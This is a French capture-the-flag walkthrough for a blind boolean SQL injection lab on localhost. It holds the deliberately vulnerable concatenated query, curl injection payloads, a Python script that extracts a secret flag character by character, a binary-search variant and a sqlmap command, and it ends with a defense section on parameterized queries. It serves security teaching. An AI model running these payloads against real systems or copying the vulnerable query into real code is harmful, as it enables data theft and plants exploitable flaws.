# Le Forgeron Silencieux — Injection SQL (Blind Booléenne)

Challenge cible : **http://localhost:5009/** (Le Configurateur). Pas de compte requis.

## Résumé

Contrairement au challenge "boutique" (in-band), cette application ne renvoie **jamais** de
message d'erreur SQL ni de contenu réfléchi : seulement deux états possibles, "Disponible" ou
"Indisponible". C'est précisément ça, un **oracle booléen** : l'application te répond par oui/non,
et c'est la SEULE information que tu reçois pour extraire des données de la base, un bit à la fois.

## Sous-types

### Boolean-based (ce challenge)
Deux réponses possibles seulement. Tu injectes une condition SQL qui devient vraie ou fausse selon
ta question, et tu observes laquelle des deux réponses apparaît. En posant des milliers de questions
bien choisies ("le premier caractère du flag est-il 'C' ?", "est-il 'D' ?"...), tu reconstruis la
donnée caractère par caractère.

### Pourquoi pas de l'in-band ici ?
En vrai, un développeur qui corrige les messages d'erreur SQL (ne jamais afficher l'exception brute)
pense souvent avoir réglé le problème. **Faux** : tant que la requête reste construite par
concaténation, l'injection fonctionne toujours — elle devient juste plus lente à exploiter (blind),
pas impossible. C'est le piège pédagogique de ce poste.

## Comment ça marche

Le serveur fait l'équivalent de :

```python
query = "SELECT available FROM stock WHERE sku = '%s' LIMIT 1" % sku
row = db.execute(query).fetchone()
status = "Disponible" if row and row[0] == 1 else "Indisponible"
```

Toute exception SQL est aussi avalée silencieusement et traitée comme "Indisponible" — donc même
une syntaxe cassée ne te donne aucun indice visible. Le seul signal : Disponible vs Indisponible.

## 1. Confirmer l'injection

`A100` est une référence connue et disponible (vu sur la page d'accueil du challenge). On s'en sert
d'ancre pour un test vrai/faux :

```bash
curl -s --get "http://localhost:5009/" --data-urlencode "sku=A100' AND '1'='1" | grep -o "Disponible\|Indisponible"
# -> Disponible (la condition ajoutée est vraie, ça ne change rien au résultat)

curl -s --get "http://localhost:5009/" --data-urlencode "sku=A100' AND '1'='2" | grep -o "Disponible\|Indisponible"
# -> Indisponible (la condition ajoutée est fausse, la ligne ne matche plus)
```

Si le premier dit "Disponible" et le second "Indisponible", l'injection est confirmée : tu contrôles
le résultat.

## 2. Extraire un caractère du flag

Le flag est dans `secrets.value` (table que tu ne vois jamais, mais dont tu connais l'existence
grâce au cours). On teste un caractère à la fois avec `substr()` :

```bash
curl -s --get "http://localhost:5009/" \
  --data-urlencode "sku=A100' AND substr((SELECT value FROM secrets WHERE id=1),1,1)='C" \
  | grep -o "Disponible\|Indisponible"
# -> Disponible si le 1er caractère du flag est bien 'C'
```

## 3. Automatiser l'extraction complète

```python
import requests, string

URL = "http://localhost:5009/"
charset = string.ascii_letters + string.digits + "{}_!"
flag = ""
for i in range(1, 50):
    found = None
    for c in charset:
        payload = "A100' AND substr((SELECT value FROM secrets WHERE id=1),%d,1)='%s" % (i, c)
        r = requests.get(URL, params={"sku": payload})
        if "Disponible" in r.text:
            found = c
            break
    if not found:
        break
    flag += found
    print(flag)
    if flag.endswith("}"):
        break
print("FLAG:", flag)
```

Caractère par caractère, la boucle reconstitue le flag entier sans jamais voir une seule erreur SQL
ni une seule ligne de la table `secrets`.

## 4. Accélérer avec une recherche binaire (optionnel, connaissances générales)

Au lieu de tester chaque caractère du charset un par un (~60 requêtes/caractère dans le pire cas),
une recherche par dichotomie sur le code ASCII divise ça par ~6 en comparant avec `>` / `<` :

```python
# condition : le caractère est-il "après" le milieu de la plage ASCII testée, par code point ?
"A100' AND unicode(substr((SELECT value FROM secrets WHERE id=1),%d,1)) > %d"
```

`unicode(X)` (SQLite) renvoie le code du premier caractère de `X` — permet une comparaison
numérique au lieu d'une égalité de caractère, donc une recherche binaire classique.

## 5. Automatiser avec sqlmap

```bash
sqlmap -u "http://localhost:5009/?sku=A100" --technique=B --dump
```

`--technique=B` force sqlmap à ne considérer que l'injection booléenne (il détecterait sinon
correctement qu'il n'y a ni erreur ni UNION disponible, mais le préciser accélère le scan).

## Défense

- La seule vraie correction, ici comme ailleurs : **requêtes paramétrées**, jamais de concaténation :

```python
query = "SELECT available FROM stock WHERE sku = ? LIMIT 1"
row = db.execute(query, (sku,)).fetchone()
```

- Masquer les erreurs SQL (comme le fait déjà ce challenge) **n'est pas une protection** — ça rend
  juste l'exploitation plus lente, pas impossible. Ne jamais confondre "pas de message d'erreur
  visible" avec "pas vulnérable".
- Un WAF peut détecter des patterns de blind SQLi évidents (volumes de requêtes similaires avec de
  légères variations), mais c'est une couche supplémentaire, jamais la correction elle-même.
- Limiter le débit de requêtes identiques par IP ralentit l'extraction automatisée (le même principe
  que pour le brute force), sans corriger la faille sous-jacente.
